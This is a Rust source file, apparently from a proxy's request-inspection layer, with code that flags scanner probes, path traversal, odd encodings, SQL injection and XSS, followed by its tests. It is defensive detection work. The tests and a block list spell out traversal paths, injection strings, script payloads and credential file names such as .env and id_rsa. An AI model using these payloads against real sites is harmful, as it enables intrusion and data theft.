fn holds_form(text: &[u8]) -> bool {
    let mut below_dashes = false;
    let mut rest = text;
    loop {
        let end = memchr::memchr2(b'\r', b'\n', rest).unwrap_or(rest.len());
        let line = &rest[..end];
        if line.is_empty() {
            below_dashes = false;
        } else if line.starts_with(b"--") {
            below_dashes = true;
        } else if below_dashes
            && (line.get(..19))
                .is_some_and(|name| name.eq_ignore_ascii_case(b"content-disposition"))
        {
            return true;
        }
        let Some(&byte) = rest.get(end) else {
            return false;
        };
        let crlf = byte == b'\r' && rest.get(end + 1) == Some(&b'\n');
        rest = &rest[end + 1 + usize::from(crlf)..];
    }
}

/// Whether the head of a part is written so that every application reads
/// it as this does: UTF-8, its lines ended by `\r\n` and nothing else, and
/// none of them going on in the next. A line that begins with a blank is
/// joined to the one above here, as the standard has it; Django reads it
/// as a line of its own that says nothing, so a file's name given there
/// is none to it, and the part a field.
fn plain_head(head: &[u8]) -> bool {
    let Ok(text) = std::str::from_utf8(head) else {
        return false;
    };
    let ends = head.iter().enumerate().all(|(i, byte)| match byte {
        b'\r' => head.get(i + 1) == Some(&b'\n'),
        b'\n' => i > 0 && head[i - 1] == b'\r' && !matches!(head.get(i + 1), Some(b' ' | b'\t')),
        _ => true,
    });
    // Python's `splitlines` ends a line at any control character, and at
    // the line and paragraph separators.
    ends && text.chars().all(|c| {
        (!c.is_control() || matches!(c, '\r' | '\n' | '\t')) && !matches!(c as u32, 0x2028 | 0x2029)
    })
}

/// The head of a part of a form, its folded lines joined.
struct Head(Vec<String>);

impl Head {
    fn of(head: &[u8]) -> Head {
        let mut lines: Vec<String> = Vec::new();
        for line in String::from_utf8_lossy(head).split('\n') {
            let line = line.strip_suffix('\r').unwrap_or(line);
            match lines.last_mut() {
                Some(last) if line.starts_with([' ', '\t']) => last.push_str(line),
                _ => lines.push(line.to_string()),
            }
        }
        Head(lines)
    }

    /// The values of the lines with this name, however it is spaced.
    fn lines<'a>(&'a self, wanted: &'a str) -> impl Iterator<Item = &'a str> {
        self.0.iter().filter_map(move |line| {
            let (name, value) = line.split_once(':')?;
            name.trim().eq_ignore_ascii_case(wanted).then_some(value)
        })
    }

    /// The field's name, its file's name, and whether every application
    /// takes it for a file: it says so in one `Content-Disposition`, in
    /// one `filename=` written plainly that is not empty (Go reads a part
    /// with an empty one as a field), with no `\` in it and no `'` outside
    /// double quotes (PHP quotes with `'` too).
    fn disposition(&self) -> (Option<&str>, Option<&str>, bool) {
        let mut dispositions = self.lines("content-disposition");
        let Some(first) = dispositions.next() else {
            return (None, None, false);
        };
        let plain_line = self.0.iter().any(|line| {
            line.split_once(':')
                .is_some_and(|(name, _)| name.eq_ignore_ascii_case("content-disposition"))
        });
        let options: Vec<(&str, &str)> = options_of(first).collect();
        let named = |wanted: &str| {
            (options.iter())
                .find(|(name, _)| name.trim().eq_ignore_ascii_case(wanted))
                .map(|(_, value)| *value)
        };
        let files = (options.iter())
            .filter(|(name, _)| name.trim().to_ascii_lowercase().starts_with("filename"))
            .count();
        // `filename=` and at once a quoted name or a token: Werkzeug reads
        // no other.
        let plain_file = segments(first).any(|segment| {
            segment.split_once('=').is_some_and(|(name, value)| {
                let value = value.trim_end();
                name.trim_start().eq_ignore_ascii_case("filename")
                    && (value.len() >= 2 && value.starts_with('"') && value.ends_with('"')
                        || !value.is_empty() && value.bytes().all(tchar))
            })
        });
        // A type first: Python's parsers take whatever comes before the
        // first `;` for it, `filename="f"` too.
        let kind = first.split(';').next().unwrap_or_default().trim();
        let typed = !kind.is_empty() && kind.bytes().all(tchar);
        let mut quoted = false;
        let mut odd = false;
        for c in first.chars() {
            match c {
                '"' => quoted = !quoted,
                '\\' => odd = true,
                '\'' if !quoted => odd = true,
                _ => {}
            }
        }
        let file = named("filename");
        let sure = dispositions.next().is_none()
            && typed
            && plain_line
            && files == 1
            && plain_file
            && !odd
            && !quoted
            && file.is_some_and(|file| !file.is_empty());
        (named("name"), file, sure)
    }
}

fn hex(byte: Option<&u8>) -> Option<u8> {
    (*byte? as char).to_digit(16).map(|d| d as u8)
}

/// Percent-decodes, and says whether an escape was cut short or not hex.
fn decode(raw: &[u8]) -> (Vec<u8>, bool) {
    let mut out = Vec::with_capacity(raw.len());
    let mut cut_short = false;
    let mut i = 0;
    while i < raw.len() {
        if raw[i] == b'%' {
            if let (Some(high), Some(low)) = (hex(raw.get(i + 1)), hex(raw.get(i + 2))) {
                out.push(high << 4 | low);
                i += 3;
                continue;
            }
            cut_short = true;
        }
        out.push(raw[i]);
        i += 1;
    }
    (out, cut_short)
}

/// Whether there is still an escape in what was decoded.
fn escaped(decoded: &[u8]) -> bool {
    decoded
        .windows(3)
        .any(|w| w[0] == b'%' && hex(Some(&w[1])).is_some() && hex(Some(&w[2])).is_some())
}

/// Replaces the two-byte forms of `.`, `/` and `\`, which are not valid
/// UTF-8 and exist only to get past a check like this one.
fn overlong(bytes: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        let plain = match (bytes[i], bytes.get(i + 1)) {
            (0xC0, Some(0xAE)) => Some(b'.'),
            (0xC0, Some(0xAF)) => Some(b'/'),
            (0xC1, Some(0x9C)) => Some(b'\\'),
            _ => None,
        };
        match plain {
            Some(byte) => {
                out.push(byte);
                i += 2;
            }
            None => {
                out.push(bytes[i]);
                i += 1;
            }
        }
    }
    out
}

/// Files and directories that hold credentials or the history of a
/// project, in lower case.
const SECRETS: [&str; 33] = [
    ".env",
    ".git",
    ".svn",
    ".hg",
    ".bzr",
    ".aws",
    ".ssh",
    ".kube",
    ".docker",
    ".dockercfg",
    ".npmrc",
    ".pypirc",
    ".netrc",
    ".pgpass",
    ".my.cnf",
    ".s3cfg",
    ".boto",
    ".htpasswd",
    ".htaccess",
    ".git-credentials",
    ".gitconfig",
    ".bash_history",
    ".zsh_history",
    ".mysql_history",
    ".ds_store",
    ".vscode",
    ".idea",
    "id_rsa",
    "id_dsa",
    "id_ecdsa",
    "id_ed25519",
    // What a Java application keeps from its visitors.
    "web-inf",
    "meta-inf",
];

/// Whether a path segment is a hidden file or directory. Nothing links to
/// one, whatever tool it is of: the ones worth stealing from change faster
/// than a list of them. Some are asked for by honest clients: the `._x`
/// that a Mac looks for beside every file `x`, `.well-known`, and those
/// that applications are reached under: `.auth`, where Azure and
/// Sourcegraph sign users in, and Sourcegraph's `.assets` and `.api`;
/// Netlify's functions, scripts and sign-in (`.netlify`); what Adobe's
/// Experience Manager serves a page's data and measurements under
/// (`.model.json`, `.rum`); Firebase's socket and its long polling (`.ws`,
/// `.lp`); Magnolia's files, pictures and API (`.resources`, `.imaging`,
/// `.rest`, and `.magnolia`, where it is run from). The list is of what
/// products serve to browsers under such a name, as a million requests of
/// people browsing showed (2026-12-14). No tool keeps a secret under one
/// of them, but for Netlify's, which writes the site's number and the
/// functions it built to `.netlify/` in a project: nothing a site that
/// serves its project's directory does not hand over anyway. A site with
/// a name of its own switches the findings off for it.
fn hidden(segment: &[u8]) -> bool {
    const HONEST: [&[u8]; 13] = [
        b".well-known",
        b".auth",
        b".assets",
        b".api",
        b".netlify",
        b".model.json",
        b".rum",
        b".ws",
        b".lp",
        b".resources",
        b".imaging",
        b".rest",
        b".magnolia",
    ];
    segment.len() > 1
        && segment[0] == b'.'
        && segment[1] != b'_'
        && segment != b".."
        && !HONEST.iter().any(|name| segment.eq_ignore_ascii_case(name))
}

/// Whether a path segment names a file or directory of secrets.
fn secret(segment: &[u8]) -> bool {
    // Windows opens `x.` and `x ` as `x`: `/api/.npmrc.` is that file to a
    // server that runs on it.
    let named = segment
        .iter()
        .rposition(|byte| !matches!(byte, b'.' | b' '))
        .map_or(0, |last| last + 1);
    let cut = named < segment.len();
    let segment = &segment[..named];
    // Nearly every segment is ruled out by its first letter.
    let first = segment.first().map(u8::to_ascii_lowercase);
    if !matches!(first, Some(b'.' | b'i' | b'w' | b'm')) || segment.len() > 32 {
        return false;
    }
    let mut lower = [0u8; 32];
    let lower = &mut lower[..segment.len()];
    lower.copy_from_slice(segment);
    lower.make_ascii_lowercase();
    let lower = &*lower;
    SECRETS.iter().any(|name| name.as_bytes() == lower)
        || lower.starts_with(b".env.")
        // Copies of the WordPress config that are served as text.
        // `wp-config.php.` is the config to Windows, and no script to the
        // server that runs what ends in `.php`.
        || (lower.starts_with(b"wp-config.") && (cut || lower != b"wp-config.php"))
}

/// What files that scanners ask for end in: scripts of platforms the site
/// may not even run, backups, databases, configs and keys. Left out on
/// purpose are endings that ordinary clients get a `404` for all day:
/// pages, images, `.json`, `.xml`, `.txt`, archives.
const TARGETS: [&str; 50] = [
    "php", "php3", "php4", "php5", "php7", "phtml", "phar", "asp", "aspx", "ashx", "asmx", "jsp",
    "jspx", "jspa", "do", "action", "cgi", "pl", "cfm", "sh", "bak", "backup", "old", "orig",
    "save", "swp", "sql", "sqlite", "sqlite3", "db", "mdb", "ini", "conf", "cfg", "config", "yml",
    "yaml", "pem", "key", "p12", "pfx", "kdbx", "tfstate", "tfvars", "env", "htpasswd", "inc",
    "log", "py", "rb",
];

/// Those of them that a server runs, and hands what follows in the path:
/// `/a.php/x` asks for `a.php`.
const RUN: [&str; 16] = [
    "php", "php3", "php4", "php5", "php7", "phtml", "phar", "asp", "aspx", "ashx", "asmx", "jsp",
    "jspx", "jspa", "cgi", "cfm",
];

/// What a file is called when it holds secrets, whatever it ends in:
/// `client_secrets.json`, `credentials.xml`, `appsettings.Development.json`.
const TELLING: [&str; 4] = ["secret", "credential", "appsettings", "service-account"];

/// Directories in the first two levels of a site that only scanners ask
/// for when they are not there.
const SCANNED: [&str; 9] = [
    "cgi-bin",
    "wp-admin",
    "phpmyadmin",
    "pma",
    "myadmin",
    "_ignition",
    "hnap1",
    "boaform",
    "actuator",
];

/// Whether a path that was not found is one a scanner would ask for. An
/// application that answers `404` for its own reasons (a package that is
/// not in a registry, a user that does not exist) does not come near this.
pub fn scanner_target(path: &str) -> Option<String> {
    // As the server that answered read it: `/wp-login.ph%70` is a script.
    let decoded = match path.contains('%') {
        true => Cow::Owned(String::from_utf8_lossy(&decode(path.as_bytes()).0).into_owned()),
        false => Cow::Borrowed(path),
    };
    let path = &*decoded;
    // What follows a `;` is not part of a name to the servers that take it
    // for parameters: `/a.php;x` asks for `a.php`.
    let segments: Vec<&str> = path
        .split('/')
        .map(|s| match s.split_once(';') {
            Some((name, _)) if !s.starts_with("..;") => name,
            _ => s,
        })
        .filter(|s| !s.is_empty() && *s != ".")
        .collect();
    // What is counted as asked for: the path without its parameters, in
    // lower case.
    let target = |segments: &[&str]| {
        let mut target = String::new();
        for segment in segments {
            target.push('/');
            target.push_str(&segment.to_ascii_lowercase());
        }
        target
    };
    // A script with more of a path after it is asked for itself:
    // `/a.php/x`. A page of a wiki that is not there,
    // `/index.php/Missing_Page`, is a `404` from a script that is, and ten
    // of them are one thing asked for; ten scripts are ten. What is asked
    // for behind a script is still counted for itself where a scanner
    // would ask for it: `/index.php/.env`.
    let run = |s: &&str| {
        s.rsplit_once('.').is_some_and(|(name, ending)| {
            !name.is_empty() && RUN.iter().any(|r| ending.eq_ignore_ascii_case(r))
        })
    };
    match segments.iter().position(run) {
        Some(script) if !sought(&segments[script + 1..]) => Some(target(&segments[..=script])),
        Some(_) => Some(target(&segments)),
        None => sought(&segments).then(|| target(&segments)),
    }
}

/// Whether the names of a path are what a scanner asks for.
fn sought(segments: &[&str]) -> bool {
    let scanned = |s: &&str| SCANNED.iter().any(|dir| s.eq_ignore_ascii_case(dir));
    if segments.iter().take(2).any(scanned)
        || segments
            .iter()
            .any(|s| hidden(s.as_bytes()) || secret(s.as_bytes()))
    {
        return true;
    }
    let Some(last) = segments.last() else {
        return false;
    };
    let name = last.to_ascii_lowercase();
    // A page that tells everything about the server, under any path, and
    // a file that says what it holds. `/secrets/42` is an application's
    // own business; `/secrets.json` is not there for anyone to fetch.
    if name.starts_with("phpinfo")
        || name.contains('.') && TELLING.iter().any(|word| name.contains(word))
    {
        return true;
    }
    // A database dump, packed or not: `site.sql.gz`.
    let dump = last
        .split('.')
        .skip(1)
        .any(|part| part.eq_ignore_ascii_case("sql"));
    dump || last.ends_with('~')
        || last.rsplit_once('.').is_some_and(|(name, ending)| {
            !name.is_empty() && TARGETS.iter().any(|t| ending.eq_ignore_ascii_case(t))
        })
}

/// A number for a path, to tell whether a client asked for it before. The
/// replicas tell each other these, so it is the same in every process and
/// every build: SipHash-2-4 under a key of its own, which is no secret, as
/// replicas share none. Two paths that share a number are found in some
/// 65,000 tries, once for every deployment; what they buy is a probe
/// counted once for two, and the paths are as the scanner checks read
/// them, so two of them are two different probes only where the upstream
/// tells them apart.
pub fn fingerprint(path: &str) -> u32 {
    use std::hash::Hasher;
    #[allow(deprecated)] // SipHash-2-4, which this is to stay.
    let mut hasher = std::hash::SipHasher::new_with_keys(PRINT_KEY[0], PRINT_KEY[1]);
    hasher.write(path.as_bytes());
    // Zero stands for "nothing" where these are kept.
    hasher.finish() as u32 | 1
}

/// The key of `fingerprint`, "porten-probes-01" as two big-endian words.
const PRINT_KEY: [u64; 2] = [0x706f_7274_656e_2d70, 0x726f_6265_732d_3031];

#[cfg(test)]
mod tests {
    #[test]
    fn a_name_is_shown_and_a_value_is_not() {
        for name in [
            "q",
            "user[email]",
            "user%5Bemail%5D",
            "first+name",
            "(body)",
            "(name)",
        ] {
            assert_eq!(shown(name), name);
        }
        for value in [
            "{\"password\":\"hunter2\"",
            "%7B%22password%22",
            "(hunter2)",
            "a b",
            "50%",
            "%3Cscript%3E",
            "",
        ] {
            assert_eq!(shown(value), "(not a name)", "{value}");
        }
        assert_eq!(shown(&"a".repeat(65)), "(not a name)");
    }

    use super::*;

    /// A path's number is the same in every process, as the replicas that
    /// tell each other of it need it to be: these are SipHash-2-4 under its
    /// key, worked out apart from this code.
    #[test]
    fn a_paths_number_is_the_same_everywhere() {
        assert_eq!(fingerprint("/old/index.php"), 0x3158_c565);
        assert_eq!(fingerprint("/wp-login.php"), 0x0dbe_b369);
    }

    fn found(uri: &str) -> Vec<&'static str> {
        let uri: http::Uri = uri.parse().unwrap();
        let found = inspect(&uri);
        Finding::ALL
            .into_iter()
            .filter(|f| found.has(*f))
            .map(Finding::name)
            .collect()
    }

    #[test]
    fn ordinary_requests_have_no_findings() {
        for uri in [
            "/",
            "/index.html",
            "/api/v1/users/42?fields=name,email&sort=-created",
            "/search?q=O%27Reilly+--+select+guide",
            "/files/100%25.png",
            "/caf%C3%A9/menu",
            "/.well-known/acme-challenge/token",
            "/.Well-Known/security.txt",
            "/.auth/me",
            "/.auth/login/aad/callback?code=x",
            // What products serve to browsers under a hidden name.
            "/.netlify/functions/hello?name=x",
            "/.netlify/identity/user",
            "/.rum/@adobe/helix-rum-js@%5E2/dist/rum-standalone.js",
            "/.model.json",
            "/.lp?start=t&ser=1&cb=1&v=5",
            "/.ws?v=5&ns=app-default-rtdb",
            "/.rest/delivery/pages/v1/home",
            "/.netlify/scripts/rum",
            "/.resources/site/webresources/css/main.css",
            "/.imaging/mte/site/480/dam/home/hero.jpg",
            "/.magnolia/admincentral",
            "/.assets/scripts/app.js",
            "/.api/graphql?Search",
            "/._photo.jpg",
            "/docs/WEB-INF-explained",
            "/a.b/c..d/...",
            "/ada/porten/src/branch/main/.env.example",
            "/ada/porten/src/branch/main/.vscode/settings.json",
            "/ada/.github",
            "/ada/porten.git/info/refs?service=git-upload-pack",
            "/wp-config.php",
            "/identity/widgets",
            "/v2/library/app/blobs/sha256:0123abcd",
        ] {
            assert_eq!(found(uri), [] as [&str; 0], "{uri}");
        }
    }

    #[test]
    fn traversal_is_found_however_it_is_written() {
        for uri in [
            "/../etc/passwd",
            "/static/../../etc/passwd",
            "/static/..",
            "/static/%2e%2e/secret",
            "/static/%2E%2e%2Fsecret",
            "/static/..%5c..%5cwindows/win.ini",
            "/app/..;/manager/html",
        ] {
            assert_eq!(found(uri), ["path_traversal"], "{uri}");
        }
        // Encoded twice, or in bytes that are not text, it is both odd and
        // a traversal.
        for uri in [
            "/static/%252e%252e%252fsecret",
            "/static/%c0%ae%c0%ae%c0%afx",
        ] {
            assert_eq!(found(uri), ["path_traversal", "odd_encoding"], "{uri}");
        }
    }

    #[test]
    fn null_bytes_and_odd_escapes_are_found() {
        assert_eq!(found("/image.php%00.png"), ["null_byte"]);
        assert_eq!(found("/a%2500b"), ["null_byte", "odd_encoding"]);
        assert_eq!(found("/a%zzb"), ["odd_encoding"]);
        assert_eq!(found("/a%2"), ["odd_encoding"]);
        assert_eq!(found("/sale?discount=50%"), ["odd_encoding"]);
        assert_eq!(found("/a%2520b"), ["odd_encoding"]);
        // Latin-1 where UTF-8 is expected.
        assert_eq!(found("/caf%E9"), ["odd_encoding"]);
    }

    #[test]
    fn secrets_at_the_top_are_found() {
        for uri in [
            "/.env",
            "/.ENV",
            "/.env.production",
            "/.git/config",
            "/api/.env",
            // As Windows opens them: a dot or a blank at the end is none.
            "/api/.npmrc.",
            "/api/.env%20",
            "/api/.git./config",
            "/wp-config.php.",
            "/blog/wp-config.php%20",
            // A name that only begins as one that is let through.
            "/.netlify.bak",
            "/.rum.zip",
            "/.lpx",
            "/backend/.git/HEAD",
            "/.aws/credentials",
            "/.ssh/id_rsa",
            "/id_rsa",
            "/wp-config.php.bak",
            "/wp-config.old",
            "/%2eenv",
            "//.env",
            // A `.` is no level, and what follows a `;` no part of a name.
            "/././.env",
            "/./.claude/settings.json",
            "/%2e/%2e/.git/config",
            "/api/./.env",
            "/api/.env;x",
            "/.env;x=y",
            // Anything hidden at the very top, whatever tool it is of.
            "/.claude/settings.json",
            "/.config/gcloud/credentials.db",
            "/.github/workflows/deploy.yml",
            "/.anything-new",
            // What a Java application keeps from its visitors.
            "/WEB-INF/web.xml",
            "/app/META-INF/MANIFEST.MF",
        ] {
            assert_eq!(found(uri), ["scanner_path"], "{uri}");
        }
    }

    /// An application puts the names of a path into its SQL and its pages
    /// as it does a parameter: `/users/<name>`, and the page that says
    /// what was not found. Each name is looked at, and the path whole, for
    /// the application that takes the rest of a path as one value.
    #[test]
    fn injections_are_found_in_paths() {
        let seen = |uri: &str| {
            let uri: http::Uri = uri.parse().unwrap();
            let found = inspect(&uri);
            let sql = found.param(Finding::SqlInjection).map(str::to_string);
            let xss = found.param(Finding::Xss).map(str::to_string);
            (sql, xss)
        };
        let path = Some("(path)".to_string());
        for uri in [
            "/users/1'%20or%20'1'='1",
            "/users/1%27%20or%201=1--",
            "/users/1%27%20or%201=1--/posts",
            "/item/1%20union%20select%201,2,3--",
            // Encoded twice, in whole or in part.
            "/users/1%2527%2520or%25201%253D1--",
            "/users/%2527%27%20or%201=1--",
            // A comment that takes the slashes of the path for its own.
            "/x'/**/or/**/1=1--/y",
            "/items/1/**/union/**/select/**/1,2,3--",
            // The rest of a path begins where the application's route
            // ends, not at the top.
            "/item/1/**/or/**/1=1",
            "/api/v2/item/1/**/union/**/select/**/1,2,3--",
            // What a server drops on the way: a name that is empty or a
            // dot, and what follows a `;`.
            "/x'/**/or//**/1=1--",
            "/x'/**/or/./**/1=1--",
            "/x'/**/or;a/**/1=1--",
            "/users/1'%20or%20'1'='1;jsessionid=1A2B",
            // A slash that is written out only once a server decodes it.
            "/item%2F1%20or%201=1",
            // A `+` is a blank to the application that decodes the name
            // once more, as a value of a query.
            "/users/1'+or+'1'='1",
            // And one that a server does not decode: a name with slashes
            // in it, however deep.
            "/api/v1/orgs/1/projects/2/repos/3/items/1%2F**%2For%2F**%2F1=1",
        ] {
            assert_eq!(seen(uri), (path.clone(), None), "{uri}");
        }
        for uri in [
            "/search/%3Cscript%3Ealert(1)%3C/script%3E",
            "/%3Csvg/onload=alert(1)%3E",
            "/a/%3Cimg%20src=x%20onerror=alert(1)%3E",
            "/p/%253Cscript%253Ealert(1)%253C%252Fscript%253E",
            "/a/b/%22%3E%3Cscript%3Ealert(1)%3C;x/script%3E",
            // Where a name is put into a tag without quotes around it.
            "/x%20onmouseover=alert(1)",
        ] {
            assert_eq!(seen(uri), (None, path.clone()), "{uri}");
        }
        // A path longer than any honest one is read name by name and
        // whole, and no further: it is `long_uri` as it is, and what a
        // client can make the proxy read is not sixteen times its length.
        let long = |attack: &str| format!("/{}/{attack}", "a@b/".repeat(LONG_URI / 4));
        assert_eq!(seen(&long("x/1'%20or%20'1'='1")), (path.clone(), None));
        assert_eq!(seen(&long("x'/**/or/**/1=1--")), (path.clone(), None));
        assert_eq!(seen(&long("x/1'+or+'1'='1")), (None, None));
        assert_eq!(seen(&long("x'/**/or;a/**/1=1--")), (None, None));
        assert_eq!(seen("/x'/**/or;a/**/1=1--"), (path.clone(), None));
        // The rest of a path begins within its first eight names.
        let below = |names: usize| format!("/{}1/**/or/**/1=1", "a@b/".repeat(names));
        assert_eq!(seen(&below(7)), (path.clone(), None));
        assert_eq!(seen(&below(8)), (None, None));
        // Honest, and struck all the same: a name in quotes that is a
        // word of SQL, as the state of Oregon is.
        assert_eq!(seen("/odata/States('OR')/Cities"), (path.clone(), None));
        // What a parameter holds is still said to be in the parameter.
        assert_eq!(
            seen("/users/1%27%20or%201=1--?q=%27+or+1%3D1--"),
            (Some("q".to_string()), None)
        );
        // Paths as people and programs write them.
        for uri in [
            "/wiki/O'Reilly_(company)",
            "/wiki/Rock_'n'_Roll",
            "/wiki/C++",
            "/wiki/C%2B%2B",
            "/wiki/AT&T",
            "/wiki/Who's_Afraid_of_Virginia_Woolf%3F",
            "/wiki/%22Heroes%22_(David_Bowie_album)",
            "/wiki/1%2B1%3D2",
            "/wiki/Select_(SQL)",
            "/wiki/Union_(set_theory)/or/Intersection",
            "/files/report%20(1).pdf",
            "/files/%5Bdraft%5D%20plan%20--%20final.txt",
            "/files/it's%20a%20%22test%22.txt",
            "/maps/@52.37,4.89,15z",
            "/a;jsessionid=1A2B3C/b;v=2",
            "/tags/c%23",
            "/shop/50%25-off",
            "/shop/2-for-1/or/3-for-2",
            "/api/v1/items/a=b,c=d",
            "/docs/select-from-where",
            "/search/l'%C3%A9t%C3%A9%20%C3%A0%20paris",
            "/u/~ada/it's.txt",
            "/calc/1+1=2",
            "/blog/2024/12/01/what's-new",
            "/t/eyJhbGciOiJIUzI1NiJ9.e30.abc_-",
            "/odata/Products(1)/Category",
            "/odata/People('russellwhyte')/Trips",
            "/odata/Orders(guid'0e1f')/$value",
            "/api/users/$metadata",
            "/m/a%7Cb",
            "/x/a,b;c=d/e",
            "/q/%22quoted%22",
            "/users/o'brien/posts/it's%20a%20'test'",
            "/repo/blob/main/src/a%3Cb%3E.rs",
            "/docs/How-to:-run-it",
            "/v2/library/app/manifests/sha256:0123abcd",
            "/a/*/b",
            "/glob/**/*.rs",
            "/math/1/2/or/3/4",
            "/price/%3C100",
            "/mail/ada@example.com/inbox",
            "/s3/bucket/key%20with%20%3Cangle%3E%20brackets",
            // The name of a link is no script in a path, which is no link:
            // a wiki writes a title so, and Matrix a room.
            "/wiki/JavaScript:_The_Good_Parts",
            "/wiki/JavaScript:_The_Good_Parts;jsessionid=1A2B",
            "/books/JavaScript:_Intro;v=2",
            "/wiki/JavaScript:_Crockford's_Parts",
            "/go/javascript:alert(1)/a=b",
            "/_matrix/client/v3/directory/room/%23javascript:matrix.org",
            "/go/javascript:alert(1)",
            "/tag/ballon-d'or-2024",
            "/wiki/Ballon%20d'or%202024",
            "/wiki/Ballon+d'or+2024",
            "/films/L'Or%20(1934)",
            "/departement/c%C3%B4te-d'or-21",
            "/a//b/./c;v=1/d'e",
            // Numbers and words of SQL as names, which the rest of a path
            // from a number on is made of.
            "/2024/12/01/or/1",
            "/2024/12/01/or/1/a@b",
            "/items/1/and/2/or/3",
            "/items/1/and/2/or/3/a@b",
            "/page/1/select/2/from/3",
            "/page/1/select/2/from/3/a@b",
            "/1/2/3/union/4/all/5",
            "/1/2/3/union/4/all/5/a@b",
            "/compare/1.0...2.0",
            "/v1/1/-/2/*/3",
            "/odds/1/in/4",
            "/odds/1/in/4/a@b",
            "/table/1/order/by/2",
            "/table/1/order/by/2/a@b",
            "/blob/1=1/x",
            "/users/42/is/not/null",
            "/users/42/is/not/null/a@b",
            "/api/1/like/%25",
            "/rooms/1/or/2/people",
            "/rooms/1/or/2/people/a@b",
            "/1/between/2/and/3",
            "/1/between/2/and/3/a@b",
            "/5/-/1=4",
            "/files/a+b/c+d=e",
            // French and Italian, where an apostrophe is part of the word,
            // and often of more than one name of a path.
            "/recettes/l'art-de-la-table/d'hiver",
            "/l'equipe/d'or/aujourd'hui",
            "/citta/dell'aquila/quartieri/sant'elia",
            "/l'%C3%A9t%C3%A9/d'apr%C3%A8s/l'ann%C3%A9e%20d'avant",
            "/c'est/la/vie/n'est-ce/pas",
            "/vini/d'asti/o/d'alba",
            "/guide/qu'est-ce%20qu'un%20%C2%AB%20select%20%C2%BB",
            "/it/dov'%C3%A8/l'uscita%20--%20nord",
        ] {
            assert_eq!(seen(uri), (None, None), "{uri}");
        }
    }

    #[test]
    fn injections_are_found_in_parameters() {
        let seen = |uri: &str| {
            let uri: http::Uri = uri.parse().unwrap();
            let found = inspect(&uri);
            let sql = found.param(Finding::SqlInjection).map(str::to_string);
            let xss = found.param(Finding::Xss).map(str::to_string);
            (sql, xss)
        };
        let (q, name) = (Some("q".to_string()), Some("(name)".to_string()));
        assert_eq!(seen("/search?q=%27+or+1%3D1--"), (q.clone(), None));
        // A `;` between two parameters, to those that cut there.
        let id = Some("id".to_string());
        assert_eq!(seen("/?a=x;id=1%20or%201=1"), (id.clone(), None));
        assert_eq!(seen("/?a=x;b=2;id=1+or+1%3D1&c=3"), (id.clone(), None));
        assert_eq!(
            seen("/users;id=1%20or%201=1/x"),
            (Some("(path)".to_string()), None)
        );
        assert_eq!(seen("/?c=sid=abc;+path=/;+max-age=1+or+2"), (None, None));
        assert_eq!(seen("/?style=width=1;height=2;x=a+or+b"), (None, None));
        let form = inspect_body(&Body::Form, b"a=x;id=1+or+1%3D1&b=2");
        assert_eq!(form.sql, id);
        assert_eq!(
            seen("/users;id=x,1%20or%201=1/x"),
            (Some("(path)".to_string()), None)
        );
        // JSON in a parameter, with escapes or without.
        let filter = Some("filter".to_string());
        assert_eq!(
            seen("/x?filter=%7B%22q%22%3A%221%5Cu0027+or+1%5Cu003d1--+%22%7D"),
            (filter.clone(), None)
        );
        assert_eq!(
            seen("/x?filter=%7B%22id%22%3A%221+or+1%3D1%22%7D"),
            (filter.clone(), None)
        );
        assert_eq!(
            seen("/x?filter=%7B%22q%22%3A%22o%27brien%22%7D"),
            (None, None)
        );
        assert_eq!(seen("/search?page=2&q='+OR+'1'='1&x=1"), (q.clone(), None));
        assert_eq!(seen("/item?q=1+union+select+1,2,3"), (q.clone(), None));
        // Encoded twice, it is still what the application may end up with.
        assert_eq!(
            seen("/item?q=%2527%2520or%25201%253D1--"),
            (q.clone(), None)
        );
        // Part of it encoded twice: an application that decodes once gets
        // `%27' or 1=1--`, which the second decoding makes a string of.
        assert_eq!(seen("/item?q=%2527%27+or+1%3D1--"), (q.clone(), None));
        assert_eq!(seen("/item?q=1%2523+or+1%3D1"), (q.clone(), None));
        assert_eq!(
            seen("/s?q=%2541%3Cscript%3Ealert(1)%3C/script%3E"),
            (None, q.clone())
        );
        assert_eq!(
            seen("/s?q=%3Cscript%3Ealert(1)%3C/script%3E"),
            (None, q.clone())
        );
        assert_eq!(
            seen("/s?a=b&q=%22+onmouseover%3D%22alert(1)"),
            (None, q.clone())
        );
        assert_eq!(seen("/go?q=javascript:alert(1)"), (None, q.clone()));
        // Both, and the first parameter of each is the one named.
        assert_eq!(
            seen("/s?id=1+or+1=1&q=%3Csvg/onload=alert(1)%3E&z='--"),
            (Some("id".to_string()), q.clone())
        );
        // In the name of a parameter, where there is nothing to name.
        assert_eq!(seen("/s?%27+or+1%3D1--=x"), (name.clone(), None));
        assert_eq!(seen("/s?%3Cscript%3E"), (None, name));

        assert_eq!(found("/item?id=1+or+1=1"), ["sql_injection"]);
        assert_eq!(found("/s?q=%3Cscript%3E"), ["xss"]);
        for uri in [
            "/search?q=O%27Reilly+--+select+guide",
            "/search?q=select+a+seat+from+the+map&page=2",
            "/api/items?filter=price:asc&fields=a,b,c&limit=10",
            "/login?next=%2Fdashboard%3Ftab%3D1&utm_source=mail",
            "/cb?code=4%2F0AX4XfWh-abc_def&state=eyJhIjoxfQ%3D%3D",
            "/s?q=a+%3C+b+and+c+%3E+d",
            "/s?q=JavaScript:+The+Good+Parts",
            "/s?t=10:30&tz=Europe%2FOslo",
            "/s?empty=&flag&x==",
        ] {
            assert_eq!(found(uri), [] as [&str; 0], "{uri}");
        }
    }

    #[test]
    fn bodies_are_told_apart_by_their_type() {
        let of = |kind: &str| Reading::of([kind]).map(|reading| reading.kinds[0].clone());
        assert_eq!(of("application/x-www-form-urlencoded"), Some(Body::Form));
        assert_eq!(
            of("Application/X-WWW-Form-Urlencoded; charset=UTF-8"),
            Some(Body::Form)
        );
        assert_eq!(of("application/json"), Some(Body::Json));
        assert_eq!(
            of("application/vnd.api+json; charset=utf-8"),
            Some(Body::Json)
        );
        assert_eq!(
            of("multipart/form-data; boundary=----x7MA4YWxk"),
            Some(Body::Multipart("----x7MA4YWxk".into()))
        );
        assert_eq!(
            of("multipart/form-data; charset=utf-8; boundary=\"a b\""),
            Some(Body::Multipart("a b".into()))
        );
        for other in [
            "multipart/form-data",
            "multipart/form-data; boundary=",
            "text/plain",
            "application/octet-stream",
            "image/png",
            "application/xml",
            "",
        ] {
            assert_eq!(of(other), None, "{other}");
        }
    }

    /// An application may read a body as JSON or as a form whatever its
    /// type says (Express with `type: '*/*'`, Flask with `force=True`, Go's
    /// `json.NewDecoder`), and a client leaves the type out to get past
